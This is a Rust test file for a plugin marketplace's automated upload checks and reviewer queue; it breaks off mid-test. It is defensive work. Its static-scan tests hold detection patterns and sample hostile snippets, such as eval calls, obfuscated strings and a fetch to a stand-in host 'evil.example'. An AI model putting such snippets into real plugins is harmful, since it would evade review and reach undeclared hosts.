//! Automated review and the review queue (ADR 0032 §4; NOT-479) on the fakes: the checks the
//! worker runs on each pending upload, the reviewers' queue and decisions, the audit log and what
//! the developer sees.
#![cfg(not(loom))]

mod support;

use std::sync::Arc;
use std::sync::atomic::Ordering;

use notcho_core::signature::hash;
use notcho_marketplace::accounts::{self, Principal};
use notcho_marketplace::listings::{
    CLAIM_SECONDS, Decision, Error, Kind, ListingInput, MAX_PACKAGE, Move, State, VersionView,
    code_diff, known_bad, pretty_code, scan_code,
};
use notcho_marketplace::ports::{Blobs, Clock, PortError, Signing};
use serde_json::{Value, json};
use support::listing_contract::{build as build_record, version as record};
use support::packages::{key, manifest, signed, signed_code, zip, zip_bytes};
use support::{BrokenStore, MemoryStore, World};

const ID: &str = "com.example.focus";

fn input() -> ListingInput {
    ListingInput {
        kind: Kind::Both,
        name: "Focus".to_owned(),
        summary: "Keeps you on task".to_owned(),
        description: String::new(),
        categories: vec![],
        homepage: None,
        source: None,
        support: None,
        icon: None,
        screenshots: vec![],
    }
}

/// A world where ada (key 1 linked) listed `ID`, and rex reviews.
async fn listed() -> (World, Principal, Principal) {
    listed_in(World::new()).await
}

async fn listed_in(world: World) -> (World, Principal, Principal) {
    let ada = world.publisher("ada@example.com", &key(1)).await;
    world
        .listings
        .put_listing(&ada, ID, &input())
        .await
        .unwrap();
    let rex = world.reviewer("rex@example.com").await;
    (world, ada, rex)
}

/// `ID` at `version` with these permissions and network hosts.
fn with_permissions(version: &str, permissions: &[&str], hosts: &[&str]) -> Value {
    let mut manifest = manifest(ID, version);
    manifest["permissions"] = json!(permissions);
    if !hosts.is_empty() {
        manifest["network"] = json!({ "hosts": hosts });
    }
    manifest
}

async fn upload(world: &World, ada: &Principal, bytes: &[u8]) {
    world.listings.upload(ada, ID, bytes).await.unwrap();
    world.clock.advance(1);
}

/// What ada sees of `version`.
async fn mine(world: &World, ada: &Principal, version: &str) -> VersionView {
    let all = world.listings.uploads(ada, ID).await.unwrap();
    all.into_iter().find(|v| v.version == version).unwrap()
}

fn report_of(view: &VersionView) -> Value {
    view.review.as_ref().unwrap().report.clone().unwrap()
}

fn reason(view: &VersionView) -> Option<String> {
    view.review.as_ref().unwrap().reason.clone()
}

/// Each check's name and outcome.
fn outcomes(report: &Value) -> Vec<(String, String)> {
    report["checks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| {
            let text = |key: &str| c[key].as_str().unwrap().to_owned();
            (text("name"), text("outcome"))
        })
        .collect()
}

/// The detail of check `name`.
fn detail(report: &Value, name: &str) -> String {
    let checks = report["checks"].as_array().unwrap();
    let check = checks.iter().find(|c| c["name"] == name).unwrap();
    check["detail"].as_str().unwrap().to_owned()
}

fn pairs(list: &[(&str, &str)]) -> Vec<(String, String)> {
    list.iter()
        .map(|(a, b)| ((*a).to_owned(), (*b).to_owned()))
        .collect()
}

/// Records `version` as pending with `bytes` as its file, as an upload would, without its checks.
async fn pending_file(world: &World, version: &str, bytes: &[u8], at: i64) {
    let digest = hash(bytes);
    let blob = format!("quarantine/{}", &digest["sha256:".len()..]);
    world.blobs.put(&blob, bytes).await.unwrap();
    let mut row = record(ID, version, State::Pending, at);
    row.sha256 = digest;
    row.blob = blob;
    row.manifest = manifest(ID, version).to_string();
    world.store.insert_version(&row).await.unwrap();
}

/// `who`'s decision, with a fresh TOTP code.
async fn decision(world: &World, who: &Principal, approve: bool, reason: Option<&str>) -> Decision {
    Decision {
        approve,
        reason: reason.map(str::to_owned),
        code: world.fresh_code(who).await,
    }
}

fn invalid(field: &'static str) -> impl Fn(Error) -> bool {
    move |error| matches!(error, Error::Account(accounts::Error::InvalidInput(f, _)) if f == field)
}

/// Publishes approved `version` (its build for `os`), as countersigning will (NOT-480).
async fn publish(world: &World, version: &str, os: Option<&str>) {
    let change = Move {
        listing_id: ID.to_owned(),
        version: version.to_owned(),
        os: os.map(str::to_owned),
        from: State::Approved,
        to: State::Published,
        actor: "signer".to_owned(),
        reason: None,
        at: world.clock.now(),
    };
    assert!(world.store.transition(&change, None).await.unwrap());
}

/// Approves `version` (its build for `os`) as `rex`.
async fn approve(world: &World, rex: &Principal, version: &str, os: Option<&str>) {
    world
        .listings
        .decide(
            rex,
            ID,
            version,
            os,
            &decision(world, rex, true, None).await,
        )
        .await
        .unwrap();
}

// The automated checks.

#[tokio::test]
async fn nothing_pending_moves_nothing() {
    let (world, _, _) = listed().await;
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
}

#[tokio::test]
async fn a_clean_package_goes_to_review_with_its_report() {
    let (world, ada, _) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    let at = world.clock.now();
    assert_eq!(world.listings.run_checks().await.unwrap(), 1);

    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::InReview);
    assert_eq!(reason(&view), None);
    let report = report_of(&view);
    assert_eq!(report["rules"], 3);
    assert_eq!(
        outcomes(&report),
        pairs(&[
            ("size", "pass"),
            ("package", "pass"),
            ("permissions", "pass"),
            ("scan", "pass"),
            ("malware", "pass"),
            ("known-bad", "pass"),
        ])
    );
    assert_eq!(
        detail(&report, "package"),
        "reads and its signature verifies"
    );
    assert_eq!(
        detail(&report, "permissions"),
        "no new permissions or hosts"
    );
    assert_eq!(detail(&report, "scan"), "no risky patterns");
    assert_eq!(detail(&report, "malware"), "clean");
    assert_eq!(
        report["diff"],
        json!({
            "previous": null, "added_permissions": [], "removed_permissions": [],
            "added_hosts": [], "removed_hosts": []
        })
    );
    // The move is logged, by the checks.
    assert_eq!(
        world.store.log(ID, "1.0.0").await.unwrap(),
        [Move {
            listing_id: ID.to_owned(),
            version: "1.0.0".to_owned(),
            os: None,
            from: State::Pending,
            to: State::InReview,
            actor: "checks".to_owned(),
            reason: None,
            at,
        }]
    );
    // A second run finds nothing left.
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
}

#[tokio::test]
async fn new_permissions_are_flagged_against_the_last_approved_version() {
    let (world, ada, rex) = listed().await;
    let first = with_permissions("1.0.0", &["storage", "network"], &["api.example.com"]);
    upload(&world, &ada, &signed_code(&first, "x", &key(1), vec![])).await;
    world.listings.run_checks().await.unwrap();
    approve(&world, &rex, "1.0.0", None).await;
    // A rejected version isn't the one compared with.
    let rejected = with_permissions("1.5.0", &["clipboard.read"], &[]);
    upload(&world, &ada, &signed_code(&rejected, "x", &key(1), vec![])).await;
    world.listings.run_checks().await.unwrap();
    world
        .listings
        .decide(
            &rex,
            ID,
            "1.5.0",
            None,
            &decision(&world, &rex, false, Some("No")).await,
        )
        .await
        .unwrap();

    let next = with_permissions(
        "2.0.0",
        &["network", "openUrl"],
        &["api.example.com", "cdn.example.com"],
    );
    upload(&world, &ada, &signed_code(&next, "x", &key(1), vec![])).await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "2.0.0").await;
    assert_eq!(view.state, State::InReview);
    let report = report_of(&view);
    assert_eq!(
        report["diff"],
        json!({
            "previous": "1.0.0", "added_permissions": ["openUrl"],
            "removed_permissions": ["storage"], "added_hosts": ["cdn.example.com"],
            "removed_hosts": []
        })
    );
    assert_eq!(outcomes(&report)[2], pairs(&[("permissions", "warn")])[0]);
    assert_eq!(
        detail(&report, "permissions"),
        "new since 1.0.0: openUrl, cdn.example.com"
    );
}

#[tokio::test]
async fn the_previous_version_is_the_latest_approved_below_this_one() {
    let (world, ada, rex) = listed().await;
    let approved = async |version: &str, permission: &str| {
        let manifest = with_permissions(version, &[permission], &[]);
        let mut other = record(ID, version, State::Approved, 0);
        let bytes = signed_code(&manifest, "x", &key(1), vec![]);
        world.blobs.put(&other.blob, &bytes).await.unwrap();
        other.manifest = manifest.to_string();
        world.store.insert_version(&other).await.unwrap();
    };
    // 0.5.0 is approved too, but older.
    approved("0.5.0", "clipboard.read").await;
    let first = with_permissions("1.0.0", &["storage"], &[]);
    upload(&world, &ada, &signed_code(&first, "x", &key(1), vec![])).await;
    world.listings.run_checks().await.unwrap();
    approve(&world, &rex, "1.0.0", None).await;
    publish(&world, "1.0.0", None).await;
    let same = with_permissions("2.0.0", &["storage"], &[]);
    let bytes = signed_code(&same, "x", &key(1), vec![]);
    pending_file(&world, "2.0.0", &bytes, 1).await;
    // 3.0.0, uploaded after 2.0.0, was approved first: it is above 2.0.0, so not compared.
    approved("3.0.0", "openUrl").await;
    world.listings.run_checks().await.unwrap();

    let report = report_of(&mine(&world, &ada, "2.0.0").await);
    assert_eq!(report["diff"]["previous"], "1.0.0");
    assert_eq!(outcomes(&report)[2], pairs(&[("permissions", "pass")])[0]);
}

#[tokio::test]
async fn a_first_version_flags_each_permission() {
    let (world, ada, _) = listed().await;
    let first = with_permissions("1.0.0", &["network"], &["api.example.com"]);
    upload(&world, &ada, &signed_code(&first, "x", &key(1), vec![])).await;
    world.listings.run_checks().await.unwrap();
    let report = report_of(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(report["diff"]["previous"], Value::Null);
    assert_eq!(report["diff"]["added_permissions"], json!(["network"]));
    assert_eq!(report["diff"]["added_hosts"], json!(["api.example.com"]));
    assert_eq!(
        detail(&report, "permissions"),
        "new in the first version: network, api.example.com"
    );
}

#[test]
fn the_static_scan_finds_risky_patterns() {
    let hosts = ["api.example.com".to_owned(), "*.cdn.example.com".to_owned()];
    let scan = |code: &str| scan_code(code, &hosts);
    assert!(scan("export default {}").is_empty());
    // eval and Function, but not names that end in them.
    assert_eq!(scan("eval(x)"), ["calls eval"]);
    assert_eq!(scan("a = window.eval(x)"), ["calls eval"]);
    assert!(scan("evaluate(x); $eval(x); my_eval(x)").is_empty());
    assert_eq!(
        scan("new Function('return 1')"),
        ["builds code with Function"]
    );
    assert!(scan("myFunction(x); isFunction(y)").is_empty());
    // Addresses on hosts the manifest doesn't declare, each once.
    assert!(scan(r#"fetch("https://api.example.com/v1")"#).is_empty());
    assert!(scan(r#"fetch("https://img.cdn.example.com/a.png")"#).is_empty());
    assert_eq!(
        scan(r#"fetch("https://cdn.example.com/"); fetch("https://cdn.example.com/b")"#),
        ["contacts undeclared host cdn.example.com"]
    );
    assert_eq!(
        scan("new WebSocket('wss://Evil.Example:443/socket')"),
        ["contacts undeclared host evil.example"]
    );
    assert_eq!(
        scan("fetch(`http://api.example.com./x`)"),
        Vec::<String>::new()
    );
    // A host built at run time, or a scheme the sandbox doesn't fetch, isn't one.
    assert!(scan("fetch(`https://${host}/x`); x = 'ftp://files.example'").is_empty());
    assert!(scan("a = 'https://'").is_empty());
    // Obfuscation: many escapes, or a long encoded string.
    let escapes = r"\x41".repeat(200);
    assert!(scan(&escapes).is_empty());
    assert_eq!(
        scan(&format!("{escapes}\\u0041")),
        ["has 201 escaped characters (obfuscated?)"]
    );
    let encoded = "QUJD".repeat(1024);
    assert_eq!(
        scan(&format!("x = '{encoded}'")),
        ["has a 4096-character encoded string (obfuscated?)"]
    );
    assert!(scan(&format!("x = '{}'", &encoded[1..])).is_empty());
    // A big script: a minified payload.
    let big = "a ".repeat(512 * 1024);
    assert!(scan(&big).is_empty());
    assert_eq!(scan(&(big + "a")), ["is over 1048576 bytes"]);
}

#[tokio::test]
async fn scan_findings_warn_and_still_go_to_review() {
    let (world, ada, _) = listed().await;
    let code = "eval(x); fetch('https://evil.example/x')";
    upload(
        &world,
        &ada,
        &signed_code(&manifest(ID, "1.0.0"), code, &key(1), vec![]),
    )
    .await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::InReview);
    let report = report_of(&view);
    assert_eq!(outcomes(&report)[3], pairs(&[("scan", "warn")])[0]);
    assert_eq!(
        detail(&report, "scan"),
        "calls eval; contacts undeclared host evil.example"
    );
}

#[tokio::test]
async fn malware_is_rejected_at_once_with_the_reason() {
    let (world, ada, _) = listed().await;
    let bytes = signed(ID, "1.0.0", &key(1));
    world.scanner.infected.lock().unwrap().push(hash(&bytes));
    upload(&world, &ada, &bytes).await;
    let at = world.clock.now();
    assert_eq!(world.listings.run_checks().await.unwrap(), 1);
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::Rejected);
    let why = "automated checks failed: malware: found Eicar-Test-Signature";
    assert_eq!(reason(&view).as_deref(), Some(why));
    assert_eq!(
        outcomes(&report_of(&view))[4],
        pairs(&[("malware", "fail")])[0]
    );
    let log = world.store.log(ID, "1.0.0").await.unwrap();
    assert_eq!(
        (log[0].to, log[0].reason.as_deref(), log[0].at),
        (State::Rejected, Some(why), at)
    );
}

#[tokio::test]
async fn a_scanner_that_fails_leaves_the_scan_to_the_reviewer() {
    let (world, ada, _) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.scanner.down.store(true, Ordering::SeqCst);
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::InReview);
    let report = report_of(&view);
    assert_eq!(outcomes(&report)[4], pairs(&[("malware", "warn")])[0]);
    assert_eq!(
        detail(&report, "malware"),
        "the malware scan didn't run (scanner down): scan it by hand"
    );
}

#[tokio::test]
async fn a_package_that_no_longer_reads_is_rejected() {
    let (world, ada, _) = listed().await;
    pending_file(&world, "1.0.0", b"not a zip", 1).await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::Rejected);
    let report = report_of(&view);
    // Without a package, nothing in it is checked.
    assert_eq!(
        outcomes(&report),
        pairs(&[
            ("size", "pass"),
            ("package", "fail"),
            ("malware", "pass"),
            ("known-bad", "pass"),
        ])
    );
    assert!(detail(&report, "package").starts_with("the package was refused: "));
    assert_eq!(report.get("diff"), None);
    // An unsigned one doesn't read either.
    let unsigned = zip(&[
        ("notcho.json", &manifest(ID, "2.0.0").to_string()),
        ("index.js", "x"),
    ]);
    pending_file(&world, "2.0.0", &unsigned, 2).await;
    // Nor one whose manifest doesn't parse.
    let unparsed = zip(&[("notcho.json", "{}"), ("index.js", "x")]);
    pending_file(&world, "3.0.0", &unparsed, 3).await;
    // Nor one whose code changed under its signature.
    let good = signed_code(&manifest(ID, "4.0.0"), "x", &key(1), vec![]);
    let mut archive = ::zip::ZipArchive::new(std::io::Cursor::new(good)).unwrap();
    let mut signature = String::new();
    std::io::Read::read_to_string(&mut archive.by_name("notcho.sig").unwrap(), &mut signature)
        .unwrap();
    let tampered = zip(&[
        ("notcho.json", &manifest(ID, "4.0.0").to_string()),
        ("index.js", "y"),
        ("notcho.sig", &signature),
    ]);
    pending_file(&world, "4.0.0", &tampered, 4).await;
    world.listings.run_checks().await.unwrap();
    for (version, why) in [
        ("2.0.0", "the package isn't signed"),
        ("3.0.0", "the package was refused: "),
        ("4.0.0", "the signature doesn't verify: "),
    ] {
        let view = mine(&world, &ada, version).await;
        assert_eq!(view.state, State::Rejected);
        assert!(
            detail(&report_of(&view), "package").starts_with(why),
            "{version}"
        );
    }
}

#[tokio::test]
async fn a_paid_package_a_notcho_older_than_1_0_0_would_run_free_is_rejected() {
    let (world, ada, _) = listed().await;
    let paid = |version: &str, engines: &str| {
        let mut manifest = manifest(ID, version);
        manifest["license"] = json!({ "marketplace": "market.notchonotcho.dev" });
        manifest["engines"]["notcho"] = json!(engines);
        signed_code(&manifest, "x", &key(1), vec![])
    };
    upload(&world, &ada, &paid("1.0.0", ">=0.9.0")).await;
    upload(&world, &ada, &paid("1.1.0", "^1.0.0")).await;
    world.listings.run_checks().await.unwrap();
    let old = mine(&world, &ada, "1.0.0").await;
    assert_eq!(old.state, State::Rejected);
    let report = report_of(&old);
    assert_eq!(outcomes(&report)[2], pairs(&[("license", "fail")])[0]);
    assert_eq!(
        detail(&report, "license"),
        "engines.notcho `>=0.9.0` allows notcho older than 1.0.0, which runs a paid plugin \
         without checking its license: require ^1.0.0 or later"
    );
    let new = mine(&world, &ada, "1.1.0").await;
    assert_eq!(new.state, State::InReview);
    let report = report_of(&new);
    assert_eq!(outcomes(&report)[2], pairs(&[("license", "pass")])[0]);
    assert_eq!(detail(&report, "license"), "requires notcho 1.0.0 or later");
}

#[tokio::test]
async fn a_package_over_the_size_limit_is_rejected() {
    let (world, ada, _) = listed().await;
    pending_file(&world, "1.0.0", &vec![0; MAX_PACKAGE + 1], 1).await;
    world.listings.run_checks().await.unwrap();
    let report = report_of(&mine(&world, &ada, "1.0.0").await);
    assert_eq!(outcomes(&report)[0], pairs(&[("size", "fail")])[0]);
    assert_eq!(detail(&report, "size"), "over 20971520 bytes");
    // At the limit is still in.
    pending_file(&world, "1.1.0", &vec![0; MAX_PACKAGE], 2).await;
    world.listings.run_checks().await.unwrap();
    let report = report_of(&mine(&world, &ada, "1.1.0").await);
    assert_eq!(detail(&report, "size"), format!("{MAX_PACKAGE} bytes"));
    assert_eq!(outcomes(&report)[0], pairs(&[("size", "pass")])[0]);
}

#[tokio::test]
async fn a_bundled_package_is_read_whole_up_to_one_byte_over_the_limit() {
    let (world, ada, _) = listed().await;
    // A package one byte over the limit (rejected itself) is still compared whole.
    let large = vec![7; MAX_PACKAGE + 1];
    let mut row = record(ID, "1.0.0", State::Rejected, 0);
    row.sha256 = hash(&large);
    world.store.insert_version(&row).await.unwrap();
    let build = zip_bytes(&[("Plugins/com.example.focus-1.0.0.notchoplugin", &large)]);
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "linux", "Focus.zip", &build)
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(
        outcomes(&build_report(&view))[1],
        pairs(&[("bundle", "pass")])[0]
    );
}

#[tokio::test]
async fn an_upload_whose_file_is_missing_is_rejected_and_the_rest_go_on() {
    let (world, ada, _) = listed().await;
    world
        .store
        .insert_version(&record(ID, "0.9.0", State::Pending, 0))
        .await
        .unwrap();
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world
        .store
        .insert_build(&build_record(ID, "1.0.0", "linux"))
        .await
        .unwrap();
    assert_eq!(world.listings.run_checks().await.unwrap(), 3);
    let why = Some(
        "automated checks failed: file: the uploaded file is missing; upload it again".to_owned(),
    );
    let old = mine(&world, &ada, "0.9.0").await;
    assert_eq!((old.state, reason(&old)), (State::Rejected, why.clone()));
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(view.state, State::InReview);
    let built = &view.builds[0];
    assert_eq!(built.state, State::Rejected);
    assert_eq!(built.review.as_ref().unwrap().reason, why);
    let log = world.store.log(ID, "0.9.0").await.unwrap();
    assert_eq!(log[0].actor, "checks");
    // Rejected, it isn't checked again.
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
}

#[tokio::test]
async fn uploads_wait_while_the_blob_store_is_down() {
    let (world, ada, _) = listed().await;
    let package = signed(ID, "1.0.0", &key(1));
    upload(&world, &ada, &package).await;
    let build = zip_bytes(&[("Plugins/com.example.focus-1.0.0.notchoplugin", &package)]);
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "linux", "Focus.zip", &build)
        .await
        .unwrap();
    world.blobs.down.store(true, Ordering::SeqCst);
    let error = world.listings.run_checks().await.unwrap_err();
    assert_eq!(error.code(), "upstream");
    assert_eq!(mine(&world, &ada, "1.0.0").await.state, State::Pending);
    world.blobs.down.store(false, Ordering::SeqCst);
    assert_eq!(world.listings.run_checks().await.unwrap(), 2);
}

#[tokio::test]
async fn an_upload_another_worker_moved_first_isnt_counted() {
    let store = Arc::new(MemoryStore::default());
    let (world, ada, _) = listed_in(World::with_store(store.clone())).await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    store.lose_races.store(true, Ordering::SeqCst);
    assert_eq!(world.listings.run_checks().await.unwrap(), 0);
}

#[tokio::test]
async fn a_broken_store_fails_the_run() {
    let world = World::with_store(Arc::new(BrokenStore));
    assert_eq!(
        world.listings.run_checks().await.unwrap_err().code(),
        "internal"
    );
}

// App builds.

/// The single-app config `notcho build --app` writes beside `Plugins/` for `ID` 1.0.0.
fn app_config(bundle_id: &str, version: &str) -> String {
    json!({
        "plugin": "Plugins/com.example.focus-1.0.0.notchoplugin",
        "app": { "name": "Focus", "bundleId": bundle_id, "version": version },
    })
    .to_string()
}

/// A macOS app's XML Info.plist, as `notcho build --app` writes it.
fn info_plist(bundle_id: &str, version: &str) -> String {
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<plist version=\"1.0\">\n<dict>\n\
         \t<key>CFBundleName</key>\n\t<string>Focus</string>\n\
         \t<key>CFBundleIdentifier</key>\n\t<string>{bundle_id}</string>\n\
         \t<key>CFBundleShortVersionString</key>\n  <string>{version}</string>\n\
         </dict>\n</plist>\n"
    )
}

/// `ID` 1.0.0 uploaded and a macOS build of it holding `files` (by default, the package, the
/// config and the Info.plist, as `notcho build --app` lays them out); returns the package.
async fn with_build(world: &World, ada: &Principal, files: &[(&str, &[u8])]) -> Vec<u8> {
    let package = signed(ID, "1.0.0", &key(1));
    upload(world, ada, &package).await;
    let mut all = files.to_vec();
    let bundled = "Focus.app/Contents/Resources/Plugins/com.example.focus-1.0.0.notchoplugin";
    let config = app_config(ID, "1.0.0");
    let plist = info_plist(ID, "1.0.0");
    if all.is_empty() {
        all.push((bundled, &package));
        all.push((
            "Focus.app/Contents/Resources/notcho-app.json",
            config.as_bytes(),
        ));
        all.push(("Focus.app/Contents/Info.plist", plist.as_bytes()));
    }
    world
        .listings
        .upload_build(ada, ID, "1.0.0", "macos", "Focus.zip", &zip_bytes(&all))
        .await
        .unwrap();
    package
}

fn build_view(view: &VersionView) -> &notcho_marketplace::listings::BuildView {
    &view.builds[0]
}

fn build_report(view: &VersionView) -> Value {
    build_view(view)
        .review
        .as_ref()
        .unwrap()
        .report
        .clone()
        .unwrap()
}

#[tokio::test]
async fn a_build_that_bundles_the_uploaded_package_goes_to_review() {
    let (world, ada, _) = listed().await;
    let package = with_build(&world, &ada, &[]).await;
    assert_eq!(world.listings.run_checks().await.unwrap(), 2);
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::InReview);
    let report = build_report(&view);
    assert_eq!(
        outcomes(&report),
        pairs(&[
            ("size", "pass"),
            ("bundle", "pass"),
            ("malware", "pass"),
            ("app", "pass"),
            ("signature", "pass"),
            ("known-bad", "pass"),
        ])
    );
    // By the hash of the package uploaded for its version.
    assert_eq!(
        detail(&report, "bundle"),
        format!(
            "bundles com.example.focus-1.0.0.notchoplugin, {}",
            hash(&package)
        )
    );
    assert_eq!(report.get("diff"), None);
    let log = world.store.log(ID, "1.0.0").await.unwrap();
    assert_eq!(log[1].os.as_deref(), Some("macos"));
}

#[tokio::test]
async fn a_build_bundling_another_package_is_rejected() {
    let (world, ada, _) = listed().await;
    let other = signed_code(&manifest(ID, "1.0.0"), "other", &key(1), vec![]);
    let bundled = "Focus/Plugins/com.example.focus-1.0.0.notchoplugin";
    let config = app_config(ID, "1.0.0");
    let package = with_build(
        &world,
        &ada,
        &[
            (bundled, &other),
            ("Focus/notcho", b"x"),
            ("Focus/notcho-app.json", config.as_bytes()),
        ],
    )
    .await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    let build = build_view(&view);
    assert_eq!(build.state, State::Rejected);
    let why = format!(
        "automated checks failed: bundle: com.example.focus-1.0.0.notchoplugin isn't {}, the \
         package of 1.0.0",
        hash(&package)
    );
    assert_eq!(build.review.as_ref().unwrap().reason, Some(why));
    // The version itself is fine.
    assert_eq!(view.state, State::InReview);
}

#[tokio::test]
async fn a_build_without_the_package_is_rejected() {
    let (world, ada, _) = listed().await;
    // A package of another name, or not in Plugins/, isn't it.
    with_build(
        &world,
        &ada,
        &[
            ("Plugins/com.example.focus-0.9.0.notchoplugin", b"x"),
            ("com.example.focus-1.0.0.notchoplugin", b"x"),
        ],
    )
    .await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::Rejected);
    assert_eq!(
        detail(&build_report(&view), "bundle"),
        "has no Plugins/com.example.focus-1.0.0.notchoplugin"
    );
}

#[tokio::test]
async fn a_build_that_isnt_a_zip_is_left_to_the_reviewer() {
    let (world, ada, _) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world
        .listings
        .upload_build(&ada, ID, "1.0.0", "macos", "Focus.dmg", b"a disk image")
        .await
        .unwrap();
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::InReview);
    let report = build_report(&view);
    assert_eq!(outcomes(&report)[1], pairs(&[("bundle", "warn")])[0]);
    assert_eq!(
        detail(&report, "bundle"),
        "not a zip: check by hand that it bundles com.example.focus-1.0.0.notchoplugin"
    );
}

#[tokio::test]
async fn an_infected_build_is_rejected() {
    let (world, ada, _) = listed().await;
    let package = signed(ID, "1.0.0", &key(1));
    let bundled = "Plugins/com.example.focus-1.0.0.notchoplugin";
    with_build(&world, &ada, &[(bundled, &package), ("EICAR", b"x")]).await;
    world.listings.run_checks().await.unwrap();
    let view = mine(&world, &ada, "1.0.0").await;
    assert_eq!(build_view(&view).state, State::Rejected);
    assert_eq!(view.state, State::InReview);
}

#[tokio::test]
async fn a_build_of_a_version_that_isnt_there_fails_the_run() {
    let (world, _, _) = listed().await;
    world.blobs.put("quarantine/b", b"x").await.unwrap();
    world
        .store
        .insert_build(&build_record(ID, "9.0.0", "macos"))
        .await
        .unwrap();
    assert_eq!(
        world.listings.run_checks().await.unwrap_err().code(),
        "not_found"
    );
}

// The review queue.

#[tokio::test]
async fn only_reviewers_with_a_session_and_totp_review() {
    let (world, ada, rex) = listed().await;
    // A developer.
    let session = world.session("ada@example.com").await;
    let ada_session = world.principal(&session).await;
    for who in [&ada, &ada_session] {
        let error = world.listings.queue(who).await.unwrap_err();
        assert_eq!(error, Error::Account(accounts::Error::Forbidden));
    }
    // A reviewer's API token.
    let mut token = rex.clone();
    token.token.scopes = vec!["publish:*".to_owned()];
    assert_eq!(
        world.listings.queue(&token).await.unwrap_err(),
        Error::Account(accounts::Error::Forbidden)
    );
    // A reviewer without TOTP.
    let mut lax = rex.clone();
    lax.account.totp_enabled = false;
    assert_eq!(
        world.listings.queue(&lax).await.unwrap_err(),
        Error::Account(accounts::Error::SecondFactorRequired)
    );
    assert!(world.listings.queue(&rex).await.unwrap().is_empty());
}

#[tokio::test]
async fn the_queue_lists_what_waits_for_a_reviewer_oldest_first() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    upload(&world, &ada, &signed(ID, "1.1.0", &key(1))).await;
    upload(&world, &ada, &signed(ID, "1.2.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    approve(&world, &rex, "1.1.0", None).await;
    // Not yet checked.
    upload(&world, &ada, &signed(ID, "1.3.0", &key(1))).await;

    let queue = world.listings.queue(&rex).await.unwrap();
    let items: Vec<(&str, Option<&str>)> = queue
        .iter()
        .map(|i| (i.version.as_str(), i.os.as_deref()))
        .collect();
    assert_eq!(
        items,
        [("1.0.0", None), ("1.0.0", Some("macos")), ("1.2.0", None)]
    );
    assert!(queue.iter().all(|i| i.listing == ID));
    assert!(queue[0].uploaded_at < queue[1].uploaded_at);
}

#[tokio::test]
async fn a_reviewer_sees_the_report_the_builds_and_the_log() {
    let (world, ada, rex) = listed().await;
    with_build(&world, &ada, &[]).await;
    world.listings.run_checks().await.unwrap();
    let view = world.listings.review(&rex, ID, "1.0.0").await.unwrap();
    assert_eq!(view.listing, ID);
    assert_eq!(view.owner, ada.account.id);
    assert_eq!(view.version.state, State::InReview);
    assert_eq!(report_of(&view.version)["rules"], 3);
    assert_eq!(build_report(&view.version)["rules"], 3);
    assert_eq!(view.log.len(), 2);
    assert_eq!(
        world.listings.review(&rex, ID, "9.0.0").await.unwrap_err(),
        Error::Account(accounts::Error::NotFound)
    );
    assert_eq!(
        world
            .listings
            .review(&rex, "com.example.none", "1.0.0")
            .await
            .unwrap_err(),
        Error::Account(accounts::Error::NotFound)
    );
    assert_eq!(
        world.listings.review(&ada, ID, "1.0.0").await.unwrap_err(),
        Error::Account(accounts::Error::Forbidden)
    );
}

#[tokio::test]
async fn approving_moves_a_version_to_approved_and_logs_who() {
    let (world, ada, rex) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    world.clock.advance(5);
    let view = world
        .listings
        .decide(
            &rex,
            ID,
            "1.0.0",
            None,
            &decision(&world, &rex, true, Some("  Looks fine ")).await,
        )
        .await
        .unwrap();
    assert_eq!(view.state, State::Approved);
    // A note with an approval is the developer's to read too.
    assert_eq!(reason(&view).as_deref(), Some("Looks fine"));
    let log = world.store.log(ID, "1.0.0").await.unwrap();
    assert_eq!(
        log[1],
        Move {
            listing_id: ID.to_owned(),
            version: "1.0.0".to_owned(),
            os: None,
            from: State::InReview,
            to: State::Approved,
            actor: rex.account.id.clone(),
            reason: Some("Looks fine".to_owned()),
            at: world.clock.now(),
        }
    );
    assert_eq!(mine(&world, &ada, "1.0.0").await.state, State::Approved);
    // Approved isn't published: the public listing still has no version, and the public view of
    // the version has no report.
    assert!(
        world
            .listings
            .listing(ID)
            .await
            .unwrap()
            .versions
            .is_empty()
    );
    let public = world.listings.version(ID, "1.0.0").await.unwrap();
    assert_eq!(public.state, State::Approved);
    assert_eq!(serde_json::to_value(&public).unwrap().get("review"), None);
}

#[tokio::test]
async fn rejecting_needs_a_reason_the_developer_sees() {
    let (world, ada, rex) = listed().await;
    upload(&world, &ada, &signed(ID, "1.0.0", &key(1))).await;
    world.listings.run_checks().await.unwrap();
    let long = "x".repeat(1001);
    for reason in [None, Some("  "), Some(long.as_str())] {
        let error = world
            .listings
            .decide(
                &rex,
